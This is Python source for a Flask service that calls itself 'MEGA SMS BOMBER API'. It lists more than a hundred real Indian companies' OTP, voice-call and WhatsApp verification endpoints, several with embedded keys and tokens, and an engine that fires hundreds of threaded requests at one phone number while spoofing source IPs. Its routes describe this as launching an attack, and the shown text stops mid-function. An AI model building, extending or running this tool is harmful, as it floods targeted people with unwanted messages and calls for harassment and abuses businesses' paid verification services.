import os, json, random, time, uuid, threading, hashlib
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests
import urllib3
from flask import Flask, jsonify, request

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

app = Flask(__name__)

J = "application/json"
F = "application/x-www-form-urlencoded"
UA = ("Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36")

# ══════════════════════════════════════════════════════════════════
#  MASTER API DATABASE
#  Placeholders: {phone} {phone91} {phoneplus91} {timestamp} {uuid}
#  cat = sms | call | whatsapp
# ══════════════════════════════════════════════════════════════════
APIS = [
 # ─────────── ✅ VERIFIED ------------------──────────
 dict(name="Swiggy_Call",   cat="call", method="POST", verified=True,
      url="https://profile.swiggy.com/api/v3/app/request_call_verification",
      headers={"Content-Type":J,"Origin":"https://www.swiggy.com","Referer":"https://www.swiggy.com/"},
      body='{"mobile":"{phone}"}'),
 dict(name="MagicPin_Call",  cat="call", method="POST", verified=True,
      url="https://webapi.magicpin.in/ultron-web/sentAuthOtp_v2/",
      headers={"Content-Type":J,"auth-secret-key":"kQLMCQBrfevxhzuPpFWT","origin":"https://magicpin.in","referer":"https://magicpin.in/"},
      body='{"phoneNumber":"91{phone}","authMethod":"call","token":""}'),
 dict(name="Refyne_IVR",     cat="call", method="POST", verified=True,
      url="https://prod-api.refyne.co.in/auth/v3/send-otp",
      headers={"Content-Type":J}, body='{"channel":"IVR","recipient":"{phone}"}'),
 dict(name="Zomato_Call",    cat="call", method="POST", verified=True,
      url="https://www.zomato.com/php/asyncLogin.php",
      headers={"Content-Type":F}, body="phone={phone}"),
 dict(name="KPN_WA",         cat="whatsapp", method="POST", verified=True,
      url="https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB",
      headers={"Content-Type":J}, body='{"phone_number":{"number":"{phone}","country_code":"+91"}}'),
 dict(name="Refyne_WA",      cat="whatsapp", method="POST", verified=True,
      url="https://prod-api.refyne.co.in/auth/v3/send-otp",
      headers={"Content-Type":J}, body='{"channel":"WHATSAPP","recipient":"{phone}"}'),
 dict(name="HERE_WA",        cat="whatsapp", method="POST", verified=True,
      url="https://app-api.here.co.in/users/v1/customer-portal/send-otp-for-portal",
      headers={"Content-Type":J},
      body='{"mobile":"{phone}","countryCodeId":"b43569eb-6798-43fb-8d27-47d55d7c544b","source":"whatsapp"}'),
 dict(name="VisitApp_WA",    cat="whatsapp", method="POST", verified=True,
      url="https://api.getvisitapp.com/v3/new-auth/login-phone",
      headers={"Content-Type":J},
      body='{"channel":"whatsapp","resend":true,"countryCode":91,"phone":"{phone}","platform":"WEB"}'),
 dict(name="NoBroker",       cat="sms", method="POST", verified=True,
      url="https://www.nobroker.in/api/v3/account/otp/send",
      headers={"Content-Type":F}, body="phone={phone}&countryCode=IN"),
 dict(name="Revv",           cat="sms", method="POST", verified=True,
      url="https://st-core-admin.revv.co.in/stCore/api/customer/v1/init",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","deviceType":"website"}'),
 dict(name="Apna",           cat="sms", method="POST", verified=True,
      url="https://production.apna.co/api/userprofile/v1/otp/",
      headers={"Content-Type":J},
      body='{"hash_type":"original","phone_number":"91{phone}","request_id":"{timestamp}","retries":0}'),
 dict(name="CreditSea",      cat="sms", method="POST", verified=True,
      url="https://backend.creditsea.com/api/v1/otp/generate-otp",
      headers={"Content-Type":J,"platform":"CREDITSEA"}, body='{"phoneNumber":"{phone}","isWebUser":true}'),
 dict(name="Udaan",          cat="sms", method="POST", verified=True,
      url="https://auth.udaan.com/api/otp/send?client_id=udaan-v2&whatsappConsent=true",
      headers={"Content-Type":F,"x-app-id":"udaan-auth"}, body="mobile={phone}"),
 dict(name="IGP",            cat="sms", method="POST", verified=True,
      url="https://www.igp.com/v2/loginSignup", headers={"Content-Type":J},
      body='{"email":"","mprefix":"91","mob":"{phone}","cid":"99","claimNumber":false,"newUserFlag":false,"verifyOtp":false,"otp":"","isGuest":false,"isInternational":false}'),
 dict(name="JioSaavn",       cat="sms", method="POST", verified=True,
      url="https://api1.jiosaavn.com/jio/sendOtp?__call=jio%2FsendOtp&api_version=4&_format=json&_marker=0&ctx=wap6dot0",
      headers={"Content-Type":J}, body='{"phone_number":"+91{phone}"}'),
 dict(name="Licious",        cat="sms", method="POST", verified=True,
      url="https://www.licious.com/auth/api/v1/sendOtp",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","countryCode":"+91"}'),
 dict(name="Zepto",          cat="sms", method="POST", verified=True,
      url="https://bff-gateway.zepto.com/api/v1/user/customer/send-otp-sms/",
      headers={"Content-Type":J}, body='{"mobileNumber":"{phone}"}'),

 # ─────────── 📞 CALL / IVR (unverified) ───────────
 dict(name="TataCapital_Voice", cat="call", method="POST",
      url="https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice",
      headers={"Content-Type":J}, body='{"phone":"{phone}","isOtpViaCallAtLogin":"true"}'),
 dict(name="1MG_Call", cat="call", method="POST",
      url="https://www.1mg.com/auth_api/v6/create_token",
      headers={"Content-Type":J}, body='{"number":"{phone}","otp_on_call":true}'),
 dict(name="Flipkart_Call", cat="call", method="POST",
      url="https://2.rome.api.flipkart.com/api/4/user/otp/generate",
      headers={"Content-Type":J}, body='{"mobileNumber":"{phone}"}'),
 dict(name="SonyLiv_Voice", cat="call", method="POST",
      url="https://apiv2.sonyliv.com/AGL/2.8/A/ENG/MWEB/IN/UP/CREATEOTP-V2",
      headers={"Content-Type":J,"app_version":"3.8.3"},
      body='{"mobileNumber":"{phone}","smsType":"Voice","channelPartnerID":"MSMIND","country":"IN","timestamp":"{timestamp}","otpSize":4,"isMobileMandatory":true,"loginType":"REGISTERORSIGNIN"}'),
 dict(name="Snitch_Voice", cat="call", method="POST",
      url="https://www.snitch.com/api/auth/resend-otp?mode=voice",
      headers={"Content-Type":J}, body='{"mobile_number":"+91{phone}"}'),
 dict(name="Ixigo_Call", cat="call", method="POST",
      url="https://www.ixigo.com/api/v4/oauth/dual/mobile/send-otp", headers={"Content-Type":F},
      body="token=0732ff21f3263cee48320831c049192e22ffa805b4ca14add9c963945e4de6dde05739779f718e1fe35faa7297ac035389752adfda0548baf249b0d9fdc6a05f&sixDigitOTP=true&prefix=%2B91&phone={phone}&resendOnCall=true"),
 dict(name="MMT_Call", cat="call", method="POST",
      url="https://www.makemytrip.com/api/umbrella/otp",
      headers={"Content-Type":J}, body='{"mobile":"{phone}"}'),
 dict(name="Rapido_Call", cat="call", method="POST",
      url="https://rapido.bike/api/v2/otp/generate",
      headers={"Content-Type":J}, body='{"mobile":"{phone}"}'),
 dict(name="Meesho_Call", cat="call", method="POST",
      url="https://api.meesho.com/v2/auth/send_otp",
      headers={"Content-Type":J}, body='{"phone":"{phone}"}'),
 dict(name="OYO_Call", cat="call", method="POST",
      url="https://api.oyoroomscrm.com/api/v2/user/send_otp",
      headers={"Content-Type":J}, body='{"phone":"{phone}"}'),
 dict(name="Astroyogi_Call", cat="call", method="POST",
      url="https://comm.astroyogi.com/api/OtpComm/SendOtp",
      headers={"Content-Type":J,"Authorization":"Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJVc2VyVHlwZSI6IldlYlVzZXIiLCJFbnRpdHlJZCI6IjAiLCJTb3VyY2VVc2VyVHlwZSI6IiIsIlNvdXJjZUVudGl0eUlkIjoiIiwibmJmIjoxNzgwMTY4NDY1LCJleHAiOjE3ODc5NDQ0NjV9."},
      body='{"phoneCode":"91","countryCode":"IN","mobileNumber":"{phone}","platform":"Web","IpAddress":"117.225.1.174","requestType":"call","countryCodeByHeader":"IN"}'),

 # ─────────── 💬 WHATSAPP (unverified) ───────────
 dict(name="EkaCare_WA", cat="whatsapp", method="POST",
      url="https://auth.eka.care/auth/init", headers={"Content-Type":J},
      body='{"payload":{"allowWhatsapp":true,"mobile":"+91{phone}"},"type":"mobile"}'),
 dict(name="MamaEarth_WA", cat="whatsapp", method="POST",
      url="https://auth.mamaearth.in/v1/auth/initiate-signup",
      headers={"Content-Type":J}, body='{"mobile":"{phone}"}'),
 dict(name="Havells_WA", cat="whatsapp", method="POST",
      url="https://havells.com/otplogin/account/otploginpost/", headers={"Content-Type":F},
      body="form_key=GvFYqgGVWCkuLoNT&mobile_number={phone}&is_whatsapp_promo=on"),
 dict(name="HeroFinCorp_WA", cat="whatsapp", method="POST",
      url="https://loans.apps.herofincorp.com/api/generateOtp",
      headers={"Content-Type":J}, body='{"phone":"{phone}","terms":true,"whatsapp":true}'),
 dict(name="MMT_WA", cat="whatsapp", method="POST",
      url="https://mapi.makemytrip.com/ext/web/pwa/send/token/SIGNUP_OTP?region=in&language=eng&currency=inr",
      headers={"Content-Type":J}, body='{"loginId":"{phone}","type":6,"isEncoded":false,"channel":["MOBILE","WHATSAPP"],"appHashKey":"@www.makemytrip.com #","countryCode":"91"}'),
 dict(name="RegistaniaChar_WA", cat="whatsapp", method="POST",
      url="https://admin.registaniachar.com/api/whatsapp/send-otp",
      headers={"Content-Type":J,"X-Signature":"6d31a2232ee5ec6e868d2eade30e657ddce8f6ff4b417818313feef6a220a553"},
      body='{"phone":"{phone}"}'),

 # ─────────── 📱 SMS CORE ───────────
 dict(name="Lenskart", cat="sms", method="POST",
      url="https://api-gateway.juno.lenskart.com/v3/customers/sendOtp",
      headers={"Content-Type":J}, body='{"phoneCode":"+91","telephone":"{phone}"}'),
 dict(name="PharmEasy", cat="sms", method="POST",
      url="https://pharmeasy.in/api/v2/auth/send-otp",
      headers={"Content-Type":J}, body='{"phone":"{phone}"}'),
 dict(name="Wakefit", cat="sms", method="POST",
      url="https://api.wakefit.co/api/consumer-sms-otp/",
      headers={"Content-Type":J}, body='{"mobile":"{phone}"}'),
 dict(name="ShipRocket", cat="sms", method="POST",
      url="https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send",
      headers={"Content-Type":J}, body='{"mobileNumber":"{phone}"}'),
 dict(name="RentoMojo", cat="sms", method="POST",
      url="https://www.rentomojo.com/api/RMUsers/isNumberRegistered",
      headers={"Content-Type":J}, body='{"phone":"{phone}"}'),
 dict(name="Khatabook", cat="sms", method="POST",
      url="https://api.khatabook.com/v1/auth/request-otp",
      headers={"Content-Type":J}, body='{"phone":"{phone}","app_signature":"wk+avHrHZf2"}'),
 dict(name="RummyCircle", cat="sms", method="POST",
      url="https://www.rummycircle.com/api/fl/auth/v3/getOtp",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","isPlaycircle":false}'),
 dict(name="PayMeIndia", cat="sms", method="POST",
      url="https://api.paymeindia.in/api/v2/authentication/phone_no_verify/",
      headers={"Content-Type":J}, body='{"phone":"{phone}","app_signature":"S10ePIIrbH3"}'),
 dict(name="PaisaOnSalary", cat="sms", method="POST",
      url="https://cms.paisaonsalary.com/api/Api/Website/InstantJourneyController/appCustomerRegisteration",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","event_name":"login"}'),
 dict(name="LoanZap", cat="sms", method="POST",
      url="https://webapi.loanzap.in/v2/apply-loan/register-user",
      headers={"Content-Type":J}, body='{"name":"Binod","mobile":"{phone}","email":"test@gmail.com","terms":"1"}'),
 dict(name="Moglix", cat="sms", method="POST",
      url="https://apinew.moglix.com/nodeApi/v1/login/sendOtpV2",
      headers={"Content-Type":J,"x-platform":"PWA"},
      body='{"email":"","phone":"{phone}","type":"p","source":"signup","buildVersion":"37.3.1","metaSource":"","device":"mobile"}'),
 dict(name="Penpencil_PW", cat="sms", method="POST",
      url="https://api.penpencil.co/v1/users/register/5eb393ee95fab7468a79d189?smsType=0",
      headers={"Content-Type":J,"client-type":"WEB","client-id":"5eb393ee95fab7468a79d189"},
      body='{"mobile":"{phone}","countryCode":"+91","subOrgId":"SUB-PWLI000"}'),
 dict(name="BajajFinserv", cat="sms", method="POST",
      url="https://apigateway.bajajfinserv.in/apigateway/otp/sso",
      headers={"Content-Type":J}, body='{"mobileNumber":"{phone}","source":"WEB"}'),
 dict(name="SmartCoin", cat="sms", method="POST",
      url="https://webapp.smartcoin.co.in/webflow/pre_auth/otp/request",
      headers={"Content-Type":J,"user_platform":"WEBFLOW","platform_code":"olyv"},
      body='{"phone_number":"{phone}","app_version":"100101","channel":"SMS","request_type":"REGISTRATION","onboarding_consent":true}'),
 dict(name="OLX", cat="sms", method="POST",
      url="https://www.olx.in/api/auth/authenticate?lang=en-IN",
      headers={"Content-Type":J,"user-agent":"okhttp/3.9.1"},
      body='{"method":"sms","phone":"{phone}","language":"en-IN","grantType":"retry"}'),
 dict(name="Sephora", cat="sms", method="POST",
      url="https://sephora.in/api/service/application/user/authentication/v1.0/login/otp?platform=6523fa5f41f4eb4c10a1d869",
      headers={"Content-Type":J,"authorization":"Bearer NjUyM2ZhNWY0MWY0ZWI0YzEwYTFkODY5Ong5Z0hpYWVpZA=="},
      body='{"mobile":"{phone}","country_code":"91"}'),
 dict(name="Droom", cat="sms", method="POST",
      url="https://api.droom.in/v1/user/send-otp",
      headers={"Content-Type":J}, body='{"phone":"{phone}","country_code":"91"}'),
 dict(name="Puma", cat="sms", method="POST",
      url="https://in.puma.com/on/demandware.store/Sites-IN-Site/en_IN/Login-OtpRegistration",
      headers={"Content-Type":F}, body="dwfrm_phone={phone}&format=ajax"),
 dict(name="Decathlon", cat="sms", method="POST",
      url="https://www.decathlon.in/api/v1/auth/sendOTP",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","isLogin":true}'),
 dict(name="Groww", cat="sms", method="POST",
      url="https://groww.in/api/v2/auth/otp/send",
      headers={"Content-Type":J}, body='{"phone":"{phone}","platform":"WEB"}'),
 dict(name="RedBus", cat="sms", method="POST",
      url="https://www.redbus.in/api/v2/auth/otp/send",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","source":"web"}'),
 dict(name="Dominos", cat="sms", method="POST",
      url="https://pizzaonline.dominos.co.in/api/v2/customer/sendOtp",
      headers={"Content-Type":J,"Origin":"https://pizzaonline.dominos.co.in","Referer":"https://pizzaonline.dominos.co.in/"},
      body='{"mobile":"{phone}"}'),
 dict(name="BigBasket", cat="sms", method="POST",
      url="https://www.bigbasket.com/bb-oauth/api/v2.0/otp/generate/",
      headers={"Content-Type":J}, body='{"mobile_number":"{phone}"}'),
 dict(name="Blinkit", cat="sms", method="POST",
      url="https://api.grofers.com/v5/otp",
      headers={"Content-Type":J,"Origin":"https://blinkit.com","Referer":"https://blinkit.com/"},
      body='{"phone":"{phone}"}'),

 # ─────────── 📱 SMS — extended pack ───────────
 dict(name="Hungama", cat="sms", method="POST",
      url="https://communication.api.hungama.com/v1/communication/otp",
      headers={"Content-Type":J},
      body='{"mobileNo":"{phone}","countryCode":"+91","appCode":"un","messageId":"1","device":"web"}'),
 dict(name="Doubtnut", cat="sms", method="POST",
      url="https://api.doubtnut.com/v4/student/login",
      headers={"Content-Type":J}, body='{"phone_number":"{phone}","language":"en"}'),
 dict(name="Snitch", cat="sms", method="POST",
      url="https://mxemjhp3rt.ap-south-1.awsapprunner.com/auth/otps/v2",
      headers={"Content-Type":J}, body='{"mobile_number":"+91{phone}"}'),
 dict(name="DaycoIndia", cat="sms", method="POST",
      url="https://ekyc.daycoindia.com/api/nscript_functions.php",
      headers={"Content-Type":F}, body="api=send_otp&brand=dayco&mob={phone}&resend_otp=resend_otp"),
 dict(name="BeepKart", cat="sms", method="POST",
      url="https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp",
      headers={"Content-Type":J}, body='{"phone":"{phone}","city":362}'),
 dict(name="LendingPlate", cat="sms", method="POST",
      url="https://lendingplate.com/api.php",
      headers={"Content-Type":F}, body="mobiles={phone}&resend=Resend"),
 dict(name="BikeFixup", cat="sms", method="POST",
      url="https://api.bikefixup.com/api/v2/send-registration-otp",
      headers={"Content-Type":J}, body='{"phone":"{phone}","app_signature":"4pFtQJwcz6y"}'),
 dict(name="WellAcademy", cat="sms", method="POST",
      url="https://wellacademy.in/store/api/numberLoginV2",
      headers={"Content-Type":J}, body='{"contact_no":"{phone}"}'),
 dict(name="MeruCab", cat="sms", method="POST",
      url="https://merucabapp.com/api/otp/generate",
      headers={"Content-Type":F}, body="mobile_number={phone}"),
 dict(name="Shemaroome", cat="sms", method="POST",
      url="https://www.shemaroome.com/users/resend_otp",
      headers={"Content-Type":F}, body="mobile_no=%2B91{phone}"),
 dict(name="Cossouq", cat="sms", method="POST",
      url="https://www.cossouq.com/mobilelogin/otp/send",
      headers={"Content-Type":F}, body="mobilenumber={phone}&otptype=register"),
 dict(name="MyImagineStore", cat="sms", method="POST",
      url="https://www.myimaginestore.com/mobilelogin/index/registrationotpsend/",
      headers={"Content-Type":F}, body="mobile={phone}"),
 dict(name="Otpless", cat="sms", method="POST",
      url="https://user-auth.otpless.app/v2/lp/user/transaction/intent/e51c5ec2-6582-4ad8-aef5-dde7ea54f6a3",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","selectedCountryCode":"+91"}'),
 dict(name="MyHubble", cat="sms", method="POST",
      url="https://api.myhubble.money/v1/auth/otp/generate",
      headers={"Content-Type":J}, body='{"phoneNumber":"{phone}","channel":"SMS"}'),
 dict(name="TataCapBiz", cat="sms", method="POST",
      url="https://businessloan.tatacapital.com/CLIPServices/otp/services/generateOtp",
      headers={"Content-Type":J}, body='{"mobileNumber":"{phone}","deviceOs":"Android","sourceName":"MitayeFaasleWebsite"}'),
 dict(name="DealShare", cat="sms", method="POST",
      url="https://services.dealshare.in/userservice/api/v1/user-login/send-login-code",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","hashCode":"k387IsBaTmn"}'),
 dict(name="Snapmint", cat="sms", method="POST",
      url="https://api.snapmint.com/v1/public/sign_up",
      headers={"Content-Type":J}, body='{"phone":"{phone}"}'),
 dict(name="HousingCom", cat="sms", method="POST",
      url="https://login.housing.com/api/v2/send-otp",
      headers={"Content-Type":J}, body='{"phone":"{phone}","country_url_name":"in"}'),
 dict(name="Netmeds", cat="sms", method="POST",
      url="https://apiv2.netmeds.com/mst/rest/v1/id/details/",
      headers={"Content-Type":J}, body='{"mobile":"{phone}"}'),
 dict(name="Nykaa", cat="sms", method="POST",
      url="https://www.nykaa.com/app-api/index.php/customer/send_otp",
      headers={"Content-Type":F},
      body="source=sms&app_version=3.0.9&mobile_number={phone}&platform=ANDROID&domain=nykaa"),
 dict(name="Animall", cat="sms", method="POST",
      url="https://animall.in/zap/auth/login",
      headers={"Content-Type":J}, body='{"phone":"{phone}","signupPlatform":"NATIVE_ANDROID"}'),
 dict(name="Entri", cat="sms", method="POST",
      url="https://entri.app/api/v3/users/check-phone/",
      headers={"Content-Type":J}, body='{"phone":"{phone}"}'),
 dict(name="Cosmofeed", cat="sms", method="POST",
      url="https://prod.api.cosmofeed.com/api/user/authenticate",
      headers={"Content-Type":J}, body='{"phone":"{phone}","version":"1.4.28"}'),
 dict(name="Aakash", cat="sms", method="POST",
      url="https://antheapi.aakash.ac.in/api/generate-lead-otp",
      headers={"Content-Type":J}, body='{"mobile_number":"{phone}","activity_type":"aakash-myadmission"}'),
 dict(name="DeHaat", cat="sms", method="POST",
      url="https://oidc.agrevolution.in/auth/realms/dehaat/custom/sendOTP",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","client_id":"kisan-app"}'),
 dict(name="A23Games", cat="sms", method="POST",
      url="https://pfapi.a23games.in/a23user/signup_by_mobile_otp/v2",
      headers={"Content-Type":J},
      body='{"mobile":"{phone}","device_id":"android123","model":"Google,Android SDK built for x86,10"}'),
 dict(name="Spencers", cat="sms", method="POST",
      url="https://jiffy.spencers.in/user/auth/otp/send",
      headers={"Content-Type":J}, body='{"mobile":"{phone}"}'),
 dict(name="ShoppersStop", cat="sms", method="POST",
      url="https://www.shoppersstop.com/services/v2_1/ssl/sendOTP/OB",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","type":"SIGNIN_WITH_MOBILE"}'),
 dict(name="LifestyleStores", cat="sms", method="POST",
      url="https://www.lifestylestores.com/in/en/mobilelogin/sendOTP",
      headers={"Content-Type":J}, body='{"signInMobile":"{phone}","channel":"sms"}'),
 dict(name="PokerBaazi", cat="sms", method="POST",
      url="https://nxtgenapi.pokerbaazi.com/oauth/user/send-otp",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","mfa_channels":"phno"}'),
 dict(name="My11Circle", cat="sms", method="POST",
      url="https://www.my11circle.com/api/fl/auth/v3/getOtp",
      headers={"Content-Type":J}, body='{"mobile":"{phone}"}'),
 dict(name="HomeTriangle", cat="sms", method="POST",
      url="https://hometriangle.com/api/partner/xauth/signup/otp",
      headers={"Content-Type":J}, body='{"mobile":"{phone}"}'),
 dict(name="WellnessForever", cat="sms", method="POST",
      url="https://paalam.wellnessforever.in/crm/v2/firstRegisterCustomer",
      headers={"Content-Type":F},
      body='method=firstRegisterApi&data={"customerMobile":"{phone}","generateOtp":"true"}'),
 dict(name="HealthMug", cat="sms", method="POST",
      url="https://api.healthmug.com/account/createotp",
      headers={"Content-Type":J}, body='{"mobile":"{phone}"}'),
 dict(name="Vyapar", cat="sms", method="GET",
      url="https://vyaparapp.in/api/ftu/v3/send/otp?country_code=91&mobile={phone}",
      headers={}, body=None),
 dict(name="Kredily", cat="sms", method="POST",
      url="https://app.kredily.com/ws/v1/accounts/send-otp/",
      headers={"Content-Type":J}, body='{"mobile":"{phone}"}'),
 dict(name="TataMotors", cat="sms", method="POST",
      url="https://cars.tatamotors.com/content/tml/pv/in/en/account/login.signUpMobile.json",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","sendOtp":"true"}'),
 dict(name="MyGov", cat="sms", method="GET",
      url="https://auth.mygov.in/regapi/register_api_ver1/?&api_key=57076294a5e2ab7fe000000112c9e964291444e07dc276e0bca2e54b&name=raj&email=&gateway=91&mobile={phone}&gender=male",
      headers={}, body=None),
 dict(name="TrulyMadly", cat="sms", method="POST",
      url="https://app.trulymadly.com/api/auth/mobile/v1/send-otp",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","locale":"IN"}'),
 dict(name="CodFirm", cat="sms", method="GET",
      url="https://api.codfirm.in/api/customers/login/otp?medium=sms&phoneNumber=%2B91{phone}&email=&storeUrl=bellavita1.myshopify.com",
      headers={}, body=None),
 dict(name="Swipe", cat="sms", method="POST",
      url="https://app.getswipe.in/api/user/mobile_login",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","resend":true}'),
 dict(name="MoreRetail", cat="sms", method="POST",
      url="https://omni-api.moreretail.in/api/v1/login/",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","hash_key":"XfsoCeXADQA"}'),
 dict(name="CountryDelight", cat="sms", method="POST",
      url="https://api.countrydelight.in/api/v1/customer/requestOtp",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","platform":"Android","mode":"new_user"}'),
 dict(name="AstroSage", cat="sms", method="GET",
      url="https://vartaapi.astrosage.com/sdk/registerAS?operation_name=signup&countrycode=91&pkgname=com.ojassoft.astrosage&appversion=23.7&lang=en&deviceid=android123&regsource=AK_Varta%20user%20app&key=-787506999&phoneno={phone}",
      headers={}, body=None),
 dict(name="Rapido_SMS", cat="sms", method="POST",
      url="https://customer.rapido.bike/api/otp",
      headers={"Content-Type":J}, body='{"mobile":"{phone}"}'),
 dict(name="ConfirmTkt", cat="sms", method="GET",
      url="https://securedapi.confirmtkt.com/api/platform/registerOutput?mobileNumber={phone}",
      headers={}, body=None),
 dict(name="BetterHalf", cat="sms", method="POST",
      url="https://api.betterhalf.ai/v2/auth/otp/send/",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","isd_code":"91"}'),
 dict(name="Charzer", cat="sms", method="POST",
      url="https://api.charzer.com/auth-service/send-otp",
      headers={"Content-Type":J}, body='{"mobile":"{phone}","appSource":"CHARZER_APP"}'),
 dict(name="Mpokket", cat="sms", method="POST",
      url="https://web-api.mpokket.in/registration/sendOtp",
      headers={"Content-Type":J}, body='{"mobile":"{phone}"}'),
 dict(name="GoKwik", cat="sms", method="POST",
      url="https://gkx.gokwik.co/v3/gkstrict/auth/otp/send",
      headers={"Content-Type":J}, body='{"phone":"{phone}","country":"in"}'),
 dict(name="NewMe", cat="sms", method="POST",
      url="https://prodapi.newme.asia/web/otp/request",
      headers={"Content-Type":J}, body='{"mobile_number":"{phone}","resend_otp_request":true}'),
 dict(name="Univest", cat="sms", method="GET",
      url="https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={phone}",
      headers={}, body=None),
 dict(name="Smytten", cat="sms", method="POST",
      url="https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode",
      headers={"Content-Type":J}, body='{"phone":"{phone}","email":"test@example.com"}'),
 dict(name="CaratLane", cat="sms", method="POST",
      url="https://www.caratlane.com/cg/dhevudu",
      headers={"Content-Type":J},
      body='{"query":"mutation {SendOtp(input: {mobile: \\"{phone}\\",isdCode: \\"91\\",otpType: \\"registerOtp\\"}) {status {message code}}}}"}'),

 # ─────────── 🌐 BOMBER-AGGREGATOR APIs (multi-SMS in 1 hit) ───────────
 dict(name="Bomb_Cyber", cat="sms", method="GET",
      url="https://thakur-bombcyber.kundanjha7782.workers.dev/?mobile={phone}",
      headers={}, body=None),
 dict(name="OTPBomber_API", cat="sms", method="GET",
      url="https://otp-bomber-api.vercel.app/api?phone={phone}",
      headers={}, body=None),
 dict(name="CallSable_API", cat="sms", method="GET",
      url="https://call-api-sable.vercel.app/bomb/{phone}",
      headers={}, body=None),
]

# ══════════════════════════════════════════════════════════════════
#  ENGINE
# ══════════════════════════════════════════════════════════════════
MAX_COUNT    = 500
MAX_WORKERS = 40
_stats_lock = threading.Lock()
STATS = {"total_hits": 0, "total_miss": 0}

def build(api, phone):
    ts  = str(int(time.time() * 1000))
    uid = uuid.uuid4().hex
    url  = api["url"].replace("{phone}", phone)
    body = (api.get("body") or "").replace("{phone}", phone)
    for k, v in [("{phone91}", "91"+phone), ("{phoneplus91}", "+91"+phone),
                 ("{timestamp}", ts), ("{uuid}", uid)]:
        url, body = url.replace(k, v), body.replace(k, v)
    headers = {"User-Agent": UA, "Accept": "application/json, text/plain, */*",
               "Accept-Language": "en-IN,en;q=0.9"}
    headers.update(api.get("headers") or {})
    if "Content-Type" not in headers or "json" not in headers.get("Content-Type", ""):
        ip = f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"
        headers["X-Forwarded-For"] = ip
    return url, headers, (body if body else None)

def fire(api, phone, timeout=8):
    try:
        url, headers, body = build(api, phone)
        if api["method"].upper() == "POST":
            r = requests.post(url, headers=headers, data=body, timeout=timeout, verify=False)
        else:
            r = requests.get(url, headers=headers, timeout=timeout, verify=False)
        ok = 200 <= r.status_code < 400 and len(r.content) > 0
        return {"api": api["name"], "cat": api["cat"], "ok": ok, "status": r.status_code}
    except Exception as e:
        return {"api": api["name"], "cat": api["cat"], "ok": False, "status": 0, "err": str(e)[:40]}

def run_bomb(phone, count, cat):
    pool = APIS if cat == "mix" else [a for a in APIS if a["cat"] == cat]
    if not pool:
        return []
    results = []
    with ThreadPoolExecutor(max_workers=min(MAX_WORKERS, count*3)) as ex:
        futs = [ex.submit(fire, a, phone) for a in pool for _ in range(count)]
        for f in as_completed(futs):
            r = f.result()
            results.append(r)
            with _stats_lock:
                STATS["total_hits" if r["ok"] else "total_miss"] += 1
    return results

def valid_phone(p):
    return p.isdigit() and len(p) == 10

# ══════════════════════════════════════════════════════════════════
#  ROUTES
# ══════════════════════════════════════════════════════════════════
@app.route("/")
def index():
    return jsonify({
        "tool": "MEGA SMS BOMBER API",
        "endpoints": {
            "GET /bomb?phone=XXXXXXXXXX&count=5&cat=sms|call|whatsapp|mix": "launch attack",
            "POST /bomb  body:{phone,count,cat}": "launch attack (JSON)",
            "GET /test?phone=XXXXXXXXXX&cat=sms": "test which APIs work for this number",
            "GET /list?cat=sms": "list all APIs",
            "GET /stats": "global stats"},
        "apis_total": len(APIS),
        "verified_apis": sum(1 for a in APIS if a.get("verified")),
        "cats": {"sms": sum(1 for a in APIS if a["cat"] == "sms"),
                 "call": sum(1 for a in APIS if a["cat"] == "call"),
                 "whatsapp": sum(1 for a in APIS if a["cat"] == "whatsapp")}})

@app.route("/list")
def listing():
    cat = request.args.get("cat")
    pool = APIS if not cat else [a for a in APIS if a["cat"] == cat]
    return jsonify({"count": len(pool),
        "apis": [{"name": a["name"], "cat": a["cat"], "verified": a.get("verified", False)} for a in pool]})

@app.route("/test")
def testing():
    phone = request.args.get("phone", "").strip()
    if not valid_phone(phone):
        return jsonify({"error": "phone must be 10 digits"}), 400
    cat = request.args.get("cat")
    pool = APIS if not cat else [a for a in APIS if a["cat"] == cat]
    out = []
    with ThreadPoolExecutor(max_workers=30) as ex:
        futs = [ex.submit(fire, a, phone, 6) for a in pool]
        for f in as_completed(futs):
            out.append(f.result())
    working = [r["api"] for r in out if r["ok"]]
    return jsonify({"phone": "+91"+phone, "tested": len(out),
                    "working_count": len(working), "working": working, "details": out})

@app.route("/bomb", methods=["GET", "POST"])
def bombing():
    if request.method == "POST":
        d = request.get_json(silent=True) or {}
        phone = (d.get("phone") or "").strip()
        count, cat = d.get("count", 5), d.get("cat", "sms")
    else:
        phone = request.args.get("phone", "").strip()
        count, cat = request.args.get("count", 5), request.args.get("cat", "sms")
    try:
        count = int(count)
    except (TypeError, ValueError):
        return jsonify({"error": "count must be integer"}), 400
    if not valid_phone(phone):
        return jsonify({"error": "phone must be 10 digits"}), 400
    if cat not in ("sms", "call", "whatsapp", "mix"):
        return jsonify({"error": "cat must be sms|call|whatsapp|mix"}), 400
    count = min(count, MAX_COUNT)
    res = run_bomb(phone, count, cat)
    ok = [r for r in res if r["ok"]]
